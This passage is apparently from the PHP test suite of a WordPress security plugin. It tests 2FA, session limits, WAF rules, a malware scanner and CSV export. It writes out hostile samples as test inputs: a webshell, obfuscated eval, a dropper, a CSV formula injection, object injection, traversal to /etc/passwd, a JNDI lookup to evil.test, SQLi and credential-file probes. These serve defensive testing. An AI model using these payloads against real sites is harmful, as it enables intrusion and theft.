	$bad_en = God_Seo_Security_Totp::enable_for_user( $ed_id, $prep['secret'], '000000' );
	god_assert( empty( $bad_en['ok'] ), 'Invalid initial OTP prevents activating 2FA lock' );

	$now_slice_ts = time();
	$code_now     = God_Seo_Security_Totp::get_code( $prep['secret'], $now_slice_ts );
	$ok_en        = God_Seo_Security_Totp::enable_for_user( $ed_id, $prep['secret'], $code_now );
	god_assert( ! empty( $ok_en['ok'] ) && 8 === count( $ok_en['backup_codes'] ), 'Valid OTP enables 2FA and returns 8 backup codes' );
	god_assert( God_Seo_Security_Totp::is_user_enabled( $ed_id ), 'User 2FA reported active' );

	// Secret stored encrypted/encoded, never raw plaintext; backup codes stored hashed, never raw.
	$stored_sec = (string) get_user_meta( $ed_id, '_god_sec_totp_secret', true );
	$stored_bak = get_user_meta( $ed_id, '_god_sec_totp_backups', true );
	god_assert( $stored_sec !== $prep['secret'], 'Stored TOTP secret is encrypted/encoded' );
	god_assert( ! in_array( $ok_en['backup_codes'][0], (array) $stored_bak, true ), 'Backup codes stored hashed only' );

	// Verify Persian numerals & replay protection in next slice.
	$next_ts    = $now_slice_ts + 30;
	$next_code  = God_Seo_Security_Totp::get_code( $prep['secret'], $next_ts );
	$pers_code  = str_replace( array( '0', '1', '2', '3', '4', '5', '6', '7', '8', '9' ), array( '۰', '۱', '۲', '۳', '۴', '۵', '۶', '۷', '۸', '۹' ), $next_code );
	god_assert( God_Seo_Security_Totp::verify_code( $prep['secret'], $pers_code, 1, $next_ts, $ed_id ), 'TOTP accepts valid Persian-digit code' );
	god_assert( ! God_Seo_Security_Totp::verify_code( $prep['secret'], $next_code, 1, $next_ts, $ed_id ), 'Replaying same TOTP code in same slice is blocked' );

	// Login filter rejects missing/invalid 2FA code, accepts one-time backup code once, rejects second use.
	$_POST['log'] = $ed_user->user_login;
	unset( $_POST['god_sec_totp'] );
	$req_err = God_Seo_Security_Totp::verify_login_totp( $ed_user, $ed_user->user_login, 'pass' );
	god_assert( is_wp_error( $req_err ) && 'god_sec_totp_required' === $req_err->get_error_code(), 'Missing 2FA code blocks login after password check' );

	$_POST['god_sec_totp'] = $ok_en['backup_codes'][0];
	$bak_ok                = God_Seo_Security_Totp::verify_login_totp( $ed_user, $ed_user->user_login, 'pass' );
	god_assert( $bak_ok instanceof WP_User && $bak_ok->ID === $ed_id, 'Single-use backup code allows login once' );

	$bak_replay = God_Seo_Security_Totp::verify_login_totp( $ed_user, $ed_user->user_login, 'pass' );
	god_assert( is_wp_error( $bak_replay ), 'Consumed backup code cannot be reused' );

	// Emergency recovery bypass skips 2FA cleanly.
	$rec_tok                  = God_Seo_Security_Loader::rotate_recovery_token();
	$_GET['god_sec_recovery'] = $rec_tok;
	$rec_ok                   = God_Seo_Security_Totp::verify_login_totp( $ed_user, $ed_user->user_login, 'pass' );
	god_assert( $rec_ok instanceof WP_User, 'Emergency recovery token bypasses 2FA safely' );

	God_Seo_Security_Totp::disable_for_user( $ed_id );
	$_POST = $old_post;
	$_GET  = $old_get;
} );

god_test( 'Security: strong password policy, idle timeout & concurrent session cap', function () {
	god_assert( is_wp_error( God_Seo_Security_Totp::check_password_policy( 'Short1A', 'ali', 10 ) ), 'Short password rejected' );
	god_assert( is_wp_error( God_Seo_Security_Totp::check_password_policy( 'alllowercase99', 'ali', 10 ) ), 'Missing uppercase rejected' );
	god_assert( is_wp_error( God_Seo_Security_Totp::check_password_policy( 'StrongAli99!', 'ali', 10 ) ), 'Username inside password rejected' );
	god_assert( is_wp_error( God_Seo_Security_Totp::check_password_policy( 'Admin12345', 'bob', 10 ) ), 'Common breached password rejected' );
	god_assert( true === God_Seo_Security_Totp::check_password_policy( 'R0bust#P@ss2026', 'bob', 10 ), 'Strong complex password accepted' );

	god_assert( God_Seo_Security_Totp::is_session_idle_expired( 1000, 15, 1901 ), 'Session expired past 15m' );
	god_assert( ! God_Seo_Security_Totp::is_session_idle_expired( 1000, 15, 1800 ), 'Active session within 15m allowed' );
	god_assert( ! God_Seo_Security_Totp::is_session_idle_expired( 1000, 0, 999999 ), 'Zero idle timeout disables expiry' );

	$uid = god_make_user( 'editor' );
	$u   = get_user_by( 'id', $uid );
	God_Seo_Security_Data::save_settings( array( 'max_concurrent_sessions' => 2 ) );
	update_user_meta(
		$uid,
		'session_tokens',
		array(
			'tok1' => array( 'login' => 100, 'expiration' => time() + 9999 ),
			'tok2' => array( 'login' => 200, 'expiration' => time() + 9999 ),
			'tok3' => array( 'login' => 300, 'expiration' => time() + 9999 ),
			'tok4' => array( 'login' => 400, 'expiration' => time() + 9999 ),
		)
	);
	God_Seo_Security_Totp::enforce_concurrent_sessions( $u->user_login, $u );
	$left = get_user_meta( $uid, 'session_tokens', true );
	god_assert_same( array( 'tok4', 'tok3' ), array_keys( $left ), 'Concurrent session cap keeps newest 2 sessions' );
	delete_user_meta( $uid, 'session_tokens' );
} );

god_test( 'Security: activity audit, throttled email alerts, 404 flood, malware scanner & safe CSV', function () {
	global $wpdb;
	God_Seo_Security_Data::save_settings(
		array(
			'activity_audit_enabled' => 1,
			'alerts_enabled'         => 1,
			'alerts_email'           => 'sec@example.com',
			'alerts_cooldown_mins'   => 15,
			'rate_limit_404_enabled' => 1,
			'rate_limit_404_max'     => 5,
		)
	);

	// 1. Throttled email alerts tested cleanly with pre_wp_mail filter (no real SMTP needed).
	$sent_mails = array();
	$mail_trap  = function ( $null, $atts ) use ( &$sent_mails ) {
		$sent_mails[] = $atts;
		return true;
	};
	add_filter( 'pre_wp_mail', $mail_trap, 10, 2 );
	delete_transient( 'god_sec_alert_cd_' . md5( 'test_evt' ) );
	$m1 = God_Seo_Security_Monitor::maybe_send_alert( 'test_evt', 'critical', 'Alert check 1' );
	$m2 = God_Seo_Security_Monitor::maybe_send_alert( 'test_evt', 'critical', 'Alert check 2' );
	remove_filter( 'pre_wp_mail', $mail_trap, 10 );
	god_assert( ! empty( $m1['sent'] ) && empty( $m2['sent'] ) && 'cooldown_active' === $m2['reason'], 'Alert email fires once and obeys cooldown throttle' );
	god_assert_same( 'sec@example.com', $sent_mails[0]['to'] );

	// 2. Role escalation logs critical activity audit event using isolated test user.
	$audit_login = 'sec_audit_u_' . wp_rand( 1000, 9999 );
	$au_id       = wp_insert_user(
		array(
			'user_login' => $audit_login,
			'user_pass'  => 'R0bust#P@ss2026',
			'user_email' => $audit_login . '@example.com',
			'role'       => 'author',
		)
	);
	$au = new WP_User( $au_id );
	$au->set_role( 'administrator' );
	$ev_tbl    = $wpdb->prefix . 'god_seo_security_events';
	$last_role = $wpdb->get_var( $wpdb->prepare( "SELECT severity FROM {$ev_tbl} WHERE event_type = 'role_changed' AND username = %s ORDER BY id DESC LIMIT 1", $audit_login ) );
	wp_delete_user( $au_id );
	god_assert_same( 'critical', $last_role, 'Promoting user to administrator logs critical role_changed audit' );

	// 3. 404 Flood limiter skips search crawlers & allowlists, bans abusive 404 scanner IP.
	$bot404 = God_Seo_Security_Monitor::record_404_hit( '66.249.66.10', 'Googlebot/2.1' );
	god_assert( ! empty( $bot404['skipped'] ), 'Googlebot is exempt from 404 flood rate limiting' );

	delete_transient( 'god_sec_404_' . God_Seo_Security_Loader::ip_hash( '198.51.100.121' ) );
	$banned_404 = false;
	for ( $i = 0; $i < 5; $i++ ) {
		$r404 = God_Seo_Security_Monitor::record_404_hit( '198.51.100.121', 'BadScanner/1.0' );
		if ( ! empty( $r404['banned'] ) ) {
			$banned_404 = true;
		}
	}
	god_assert( $banned_404, '404 Flood auto-bans abusive scanner after threshold' );

	// 4. Heuristic malware scanner + environment surface audit.
	god_assert_same( array(), God_Seo_Security_Monitor::scan_file_content( "<?php\necho esc_html( 'clean' );\n", 'theme/clean.php', false ), 'Clean PHP yields zero malware findings' );
	$hits_eval = God_Seo_Security_Monitor::scan_file_content( "<?php\n@eval(base64_decode('aGVsbG8='));\n", 'theme/bad.php', false );
	god_assert( ! empty( $hits_eval ) && 'eval_obfuscated' === $hits_eval[0]['rule'], 'Heuristic scanner detects eval(base64_decode())' );
	$hits_up   = God_Seo_Security_Monitor::scan_file_content( "<?php\nmove_uploaded_file(\$_FILES['f']['tmp_name'], 'a.php');\n", 'uploads/index.php', true );
	god_assert( ! empty( $hits_up ) && 'uploads_php_exec' === $hits_up[0]['rule'], 'Heuristic scanner catches executable code in uploads PHP' );
	$env = God_Seo_Security_Monitor::audit_environment();
	god_assert( isset( $env['checks'], $env['total_updates'] ), 'Environment audit returns surface checks and local update counters' );

	// 5. CSV export neutralizes spreadsheet formulas.
	God_Seo_Security_Data::log_event( 'csv_probe', 'low', "=CMD|' /C calc'!A0" );
	$csv = God_Seo_Security_Monitor::export_events_csv( 50 );
	god_assert( 0 === strpos( $csv, "\xEF\xBB\xBF" ) && false !== strpos( $csv, "\"'=CMD|" ), 'Security CSV export starts with UTF-8 BOM and neutralizes formula cells' );
} );

god_test( 'Security: code-review regressions (import @type, cache boundary, atomic portal, backdoored index.php & POI)', function () {
	global $wpdb;

	// 1. JSON settings import preserves @type/@context keys cleanly.
	god_as_user( 'administrator' );
	$orig_tpl = get_option( 'god_seo_schema_templates', null );
	$imp_res  = god_rest(
		'POST',
		'/god-seo/v1/tools-action',
		array(
			'tool'      => 'import_settings_json',
			'json_data' => wp_json_encode(
				array(
					'god_seo_schema_templates' => array(
						'article' => array(
							'@context' => 'https://schema.org',
							'@type'    => 'NewsArticle',
						),
					),
				)
			),
		)
	);
	$imp_data = $imp_res->get_data();
	god_assert( 200 === $imp_res->get_status() && is_array( $imp_data ) && ! empty( $imp_data['success'] ), 'JSON import succeeds cleanly' );
	$imported_tpl = get_option( 'god_seo_schema_templates', array() );
	god_assert_same( 'NewsArticle', isset( $imported_tpl['article']['@type'] ) ? $imported_tpl['article']['@type'] : '', 'import_settings_json preserves @type schema key' );
	if ( null === $orig_tpl ) {
		delete_option( 'god_seo_schema_templates' );
	} else {
		update_option( 'god_seo_schema_templates', $orig_tpl );
	}

	// 2. Page Cache exclusion uses path boundary (slug 'app' skips /app but caches /apple-watch/).
	$old_srv    = $_SERVER;
	$old_cur_id = get_current_user_id();
	$old_speed  = get_option( 'god_seo_speed', null );
	wp_set_current_user( 0 );
	$home_p   = wp_parse_url( home_url( '/' ) );
	$host_hdr = isset( $home_p['host'] ) ? $home_p['host'] . ( isset( $home_p['port'] ) ? ':' . $home_p['port'] : '' ) : 'localhost';
	update_option( 'god_seo_speed', array_merge( is_array( $old_speed ) ? $old_speed : array(), array( 'enable_page_cache' => 1 ) ) );
	God_Seo_Security_Data::save_settings( array( 'custom_login_slug' => 'app', 'staff_portal_prefix' => 'god-staff' ) );
	$engine = new God_Seo_Speed_Engine();
	$ref_m  = new ReflectionMethod( 'God_Seo_Speed_Engine', 'is_cacheable_request' );
	$ref_m->setAccessible( true );
	$_SERVER['HTTP_HOST']      = $host_hdr;
	$_SERVER['REQUEST_METHOD'] = 'GET';
	$_SERVER['REQUEST_URI']    = '/apple-watch/';
	$apple_cacheable           = $ref_m->invoke( $engine );
	$_SERVER['REQUEST_URI']    = '/app';
	$login_cacheable           = $ref_m->invoke( $engine );
	god_assert( true === $apple_cacheable && false === $login_cacheable, 'Page cache boundary keeps /apple-watch/ cacheable while bypassing /app' );
	if ( null === $old_speed ) {
		delete_option( 'god_seo_speed' );
	} else {
		update_option( 'god_seo_speed', $old_speed );
	}
	$_SERVER = $old_srv;
	wp_set_current_user( $old_cur_id );

	// 3. Atomic login_portal consumption blocks 2nd hit when max_uses = 1.
	$ed_id  = god_make_user( 'editor' );
	$ed_u   = get_user_by( 'id', $ed_id );
	$portal = God_Seo_Security_Login::create_staff_link(
		array(
			'label'         => 'پورتال تک‌مصرف',
			'link_mode'     => 'login_portal',
			'slug'          => 'one-shot-portal-' . wp_rand( 100, 999 ),
			'allowed_roles' => 'editor',
			'allowed_ips'   => '203.0.113.50/32',
			'max_uses'      => 1,
		)
	);
	$tbl  = $wpdb->prefix . 'god_seo_staff_links';
	$prow = $wpdb->get_row( $wpdb->prepare( "SELECT * FROM {$tbl} WHERE id = %d", (int) $portal['id'] ), ARRAY_A );
	$s1   = God_Seo_Security_Login::issue_staff_session( $ed_u, $prow, '203.0.113.50', false );
	$s2   = God_Seo_Security_Login::issue_staff_session( $ed_u, $prow, '203.0.113.50', false );
	god_assert( is_string( $s1 ) && is_wp_error( $s2 ) && 'god_sec_link_exhausted' === $s2->get_error_code(), 'Portal session enforces atomic max_uses=1 cleanly' );

	// 4. Allowlisted IP exempt from suspicious auto-ban; guest POST PHP Object Injection blocked by WAF; backdoored uploads/index.php flagged.
	God_Seo_Security_Data::add_rule( 'allow', '192.0.2.5', 'allow regression', 'manual' );
	$allow_hit = God_Seo_Security_Firewall::record_suspicious_hit( '192.0.2.5', 99, 'allow test' );
	god_assert( empty( $allow_hit['banned'] ) && 0 === $allow_hit['score'], 'Allowlisted IP is never auto-banned' );

	$poi = God_Seo_Security_Firewall::evaluate_request(
		array(
			'ip'            => '198.51.100.75',
			'uri'           => '/contact/',
			'query'         => '',
			'method'        => 'POST',
			'ua'            => 'Mozilla/5.0',
			'post_raw'      => '{"payload":"O:8:\\"StdClass\\":1:{s:1:\\"a\\";s:1:\\"b\\";}"}',
			'is_user_admin' => false,
			'is_editor'     => false,
			'is_login_path' => false,
		)
	);
	god_assert( ! $poi['allow'] && 'waf_post_payload' === $poi['code'], 'WAF catches unauthenticated POST PHP Object Injection' );

	$uploads = wp_upload_dir();
	$up_dir  = ! empty( $uploads['basedir'] ) ? $uploads['basedir'] : ( WP_CONTENT_DIR . '/uploads' );
	$sub_up  = trailingslashit( $up_dir ) . 'god-sec-test-sub';
	wp_mkdir_p( $sub_up );
	file_put_contents( $sub_up . '/index.php', "<?php eval(\$_POST['cmd']);\n" );
	$found_bad = God_Seo_Security_Integrity::scan_uploads_for_php( $up_dir );
	@unlink( $sub_up . '/index.php' );
	@rmdir( $sub_up );
	god_assert( in_array( 'god-sec-test-sub/index.php', $found_bad, true ), 'Uploads scanner detects backdoored index.php' );

	// Clean up test rules, test staff links, transients & test option overrides cleanly.
	$wpdb->query( "DELETE FROM {$wpdb->prefix}god_seo_security_rules WHERE ip_cidr LIKE '192.0.2.%' OR ip_cidr LIKE '198.51.100.%' OR ip_cidr LIKE '203.0.113.%'" );
	$wpdb->query( "DELETE FROM {$wpdb->prefix}god_seo_staff_links WHERE allowed_ips LIKE '%203.0.113.%'" );
	delete_transient( 'god_seo_sec_active_rules' );
	delete_transient( 'god_sec_alert_cd_' . md5( 'test_evt' ) );
	delete_option( God_Seo_Security_Data::OPTION_KEY );
} );

god_test( 'Security: v2.7.2 hardened WAF, log throttling, strike escalation, radar & deeper monitoring', function () {
	global $wpdb;
	$ev_tbl = $wpdb->prefix . 'god_seo_security_events';
	God_Seo_Security_Data::save_settings(
		array(
			'waf_enabled'           => 1,
			'waf_block_probes'      => 1,
			'waf_block_sqli_xss'    => 1,
			'seo_block_scanners'    => 1,
			'waf_auto_ban_score'    => 5,
			'activity_audit_enabled' => 1,
		)
	);

	// 1. Expanded real-world probes, uploads PHP execution, double-encoded traversal, JNDI, SQLi & scanners.
	$cases = array(
		array( 'uri' => '/.aws/credentials', 'query' => '', 'ua' => 'Mozilla/5.0', 'expect' => 'waf_probe' ),
		array( 'uri' => '/stripe.env', 'query' => '', 'ua' => 'Mozilla/5.0', 'expect' => 'waf_probe' ),
		array( 'uri' => '/firebase-adminsdk.json', 'query' => '', 'ua' => 'Mozilla/5.0', 'expect' => 'waf_probe' ),
		array( 'uri' => '/wp-config.save', 'query' => '', 'ua' => 'Mozilla/5.0', 'expect' => 'waf_probe' ),
		array( 'uri' => '/wp-content/uploads/2026/12/backdoor.php', 'query' => '', 'ua' => 'Mozilla/5.0', 'expect' => 'waf_uploads_php' ),
		array( 'uri' => '/%252e%252e%252fetc/passwd', 'query' => '', 'ua' => 'Mozilla/5.0', 'expect' => 'waf_traversal' ),
		array( 'uri' => '/', 'query' => 'q=${jndi:ldap://evil.test/a}', 'ua' => 'Mozilla/5.0', 'expect' => 'waf_traversal' ),
		array( 'uri' => '/', 'query' => 'id=1;WAITFOR+DELAY+\'0:0:5\'', 'ua' => 'Mozilla/5.0', 'expect' => 'waf_payload' ),
		array( 'uri' => '/', 'query' => '', 'ua' => 'feroxbuster/2.10', 'expect' => 'waf_scanner' ),
	);
	foreach ( $cases as $c ) {
		$d = God_Seo_Security_Firewall::evaluate_request(
			array(
				'ip'            => '198.51.100.150',
				'uri'           => $c['uri'],
				'query'         => $c['query'],
				'method'        => 'GET',
				'ua'            => $c['ua'],
				'is_user_admin' => false,
			)
		);
		god_assert( ! $d['allow'] && $c['expect'] === $d['code'], 'Hardened WAF caught ' . $c['expect'] . ' for ' . $c['uri'] . '?' . $c['query'] );
	}

	// Standard ACME .well-known path must pass cleanly.
	$acme = God_Seo_Security_Firewall::evaluate_request(
		array( 'ip' => '198.51.100.150', 'uri' => '/.well-known/acme-challenge/token123', 'query' => '', 'method' => 'GET', 'ua' => 'Mozilla/5.0', 'is_user_admin' => false )
	);
	god_assert( ! empty( $acme['allow'] ), '.well-known/acme-challenge is never blocked by probe patterns' );

	// 2. ip_blocked log throttle suppresses duplicate burst rows cleanly within 60s.
	$tip = '198.51.100.151';
	delete_transient( 'god_sec_blklog_' . God_Seo_Security_Loader::ip_hash( $tip ) );
	$t1 = God_Seo_Security_Firewall::check_blocked_log_throttle( $tip );
	$t2 = God_Seo_Security_Firewall::check_blocked_log_throttle( $tip );
	$t3 = God_Seo_Security_Firewall::check_blocked_log_throttle( $tip );
	god_assert( true === $t1['log'] && false === $t2['log'] && false === $t3['log'] && 2 === $t3['suppressed'], 'ip_blocked log throttle logs once per 60s and tracks suppressed burst count' );
	delete_transient( 'god_sec_blklog_' . God_Seo_Security_Loader::ip_hash( $tip ) );

	// 3. Progressive WAF strike escalation (60m -> 360m -> 1440m).
	$eip   = '198.51.100.152';
	$ehash = God_Seo_Security_Loader::ip_hash( $eip );
	delete_transient( 'god_sec_score_' . $ehash );
	delete_transient( 'god_sec_waf_esc_' . $ehash );
	$s1 = God_Seo_Security_Firewall::record_suspicious_hit( $eip, 6, 'strike 1' );
	$s2 = God_Seo_Security_Firewall::record_suspicious_hit( $eip, 6, 'strike 2' );
	$s3 = God_Seo_Security_Firewall::record_suspicious_hit( $eip, 6, 'strike 3' );
	god_assert( ! empty( $s1['banned'] ) && 60 === $s1['duration_mins'], '1st WAF strike bans for 60 minutes' );
	god_assert( ! empty( $s2['banned'] ) && 360 === $s2['duration_mins'], '2nd WAF strike escalates to 360 minutes' );
	god_assert( ! empty( $s3['banned'] ) && 1440 === $s3['duration_mins'], '3rd WAF strike escalates to 1440 minutes' );
	delete_transient( 'god_sec_waf_esc_' . $ehash );

	// 4. 6G .htaccess rules preserve HTTP DELETE for WordPress REST API.
	$hta_6g = God_Seo_Security_Hardening_Pro::build_root_htaccess_rules( array( 'htaccess_6g_rules' => 1 ) );
	god_assert( false !== strpos( $hta_6g, 'TRACE|TRACK|DEBUG' ) && ! preg_match( '/REQUEST_METHOD[^\n]*DELETE/i', $hta_6g ), '6G .htaccess rules block TRACE/TRACK/DEBUG without breaking REST DELETE' );

	// 5. Stronger heuristic malware signatures catch dynamic superglobal calls & droppers.
	$h_dyn  = God_Seo_Security_Monitor::scan_file_content( "<?php\n\$_POST['fn'](\$_POST['arg']);\n", 'theme/shell.php', false );
	$h_drop = God_Seo_Security_Monitor::scan_file_content( "<?php\nfile_put_contents('x.php', file_get_contents('php://input'));\n", 'theme/drop.php', false );
	god_assert( ! empty( $h_dyn ) && 'dynamic_superglobal_call' === $h_dyn[0]['rule'], 'Malware scanner catches dynamic superglobal webshell invocation' );
	god_assert( ! empty( $h_drop ) && 'file_write_superglobal' === $h_drop[0]['rule'], 'Malware scanner catches PHP dropper writing from php://input' );

	// 6. New-IP admin login anomaly + CSV user_agent column + Top Threat IPs radar table + Overview URI column.
	$old_srv = $_SERVER;
	$aid     = god_make_user( 'administrator' );
	$au      = get_user_by( 'id', $aid );
	delete_user_meta( $aid, '_god_sec_known_ips' );
	$_SERVER['REMOTE_ADDR'] = '198.51.100.160';
	God_Seo_Security_Loader::reset_ip_cache();
	God_Seo_Security_Login::on_login_success( $au->user_login, $au );
	$_SERVER['REMOTE_ADDR'] = '198.51.100.161';
	God_Seo_Security_Loader::reset_ip_cache();
	God_Seo_Security_Login::on_login_success( $au->user_login, $au );
	$new_ip_cnt = (int) $wpdb->get_var( $wpdb->prepare( "SELECT COUNT(*) FROM {$ev_tbl} WHERE event_type = 'login_new_ip' AND username = %s", $au->user_login ) );
	god_assert( $new_ip_cnt >= 1, 'Admin login from a new unseen IP records login_new_ip anomaly event' );

	// add_user_role escalation logs critical role_changed audit event.
	$ed_id = god_make_user( 'editor' );
	$ed_u  = new WP_User( $ed_id );
	$ed_u->add_role( 'administrator' );
	$add_role_sev = $wpdb->get_var( $wpdb->prepare( "SELECT severity FROM {$ev_tbl} WHERE event_type = 'role_changed' AND username = %s ORDER BY id DESC LIMIT 1", $ed_u->user_login ) );
	god_assert_same( 'critical', $add_role_sev, 'add_user_role(administrator) logs critical role_changed event' );

	// CSV export includes user_agent column cleanly.
	$csv = God_Seo_Security_Monitor::export_events_csv( 20 );
	god_assert( false !== strpos( $csv, 'method,uri,user_agent,reason,created_at' ), 'Security CSV export includes user_agent column' );

	// Overview includes URI column and IPs report includes Top Threat IPs radar table.
	god_as_user( 'administrator' );
	$ov_rep  = God_Seo_Security_Reports::report_overview();
	$ips_rep = God_Seo_Security_Reports::report_ips();
	$ov_json = wp_json_encode( $ov_rep, JSON_UNESCAPED_UNICODE );
	$ip_json = wp_json_encode( $ips_rep, JSON_UNESCAPED_UNICODE );
	god_assert( false !== strpos( $ov_json, 'مسیر درخواستی' ), 'Security Overview events table displays requested URI column' );
	god_assert( false !== strpos( $ip_json, 'رادار رصد آی‌پی‌های مهاجم' ), 'Security IPs report renders 24h Top Threat IPs radar table' );

	// Daily integrity watchdog flags rogue PHP file in uploads.
	$uploads = wp_upload_dir();
	$up_dir  = ! empty( $uploads['basedir'] ) ? $uploads['basedir'] : ( WP_CONTENT_DIR . '/uploads' );
	$rogue   = trailingslashit( $up_dir ) . 'god-daily-probe.php';
	file_put_contents( $rogue, "<?php // daily probe\n" );
	God_Seo_Security_Loader::run_daily();
	@unlink( $rogue );
	$alert_cnt = (int) $wpdb->get_var( "SELECT COUNT(*) FROM {$ev_tbl} WHERE event_type = 'integrity_alert'" );
	god_assert( $alert_cnt >= 1, 'Daily integrity watchdog logs critical integrity_alert on rogue uploads PHP' );

	// Cleanup.
	$wpdb->query( "DELETE FROM {$wpdb->prefix}god_seo_security_rules WHERE ip_cidr LIKE '198.51.100.%'" );
	delete_transient( 'god_seo_sec_active_rules' );
	delete_option( God_Seo_Security_Data::OPTION_KEY );
	$_SERVER = $old_srv;
	God_Seo_Security_Loader::reset_ip_cache();
} );
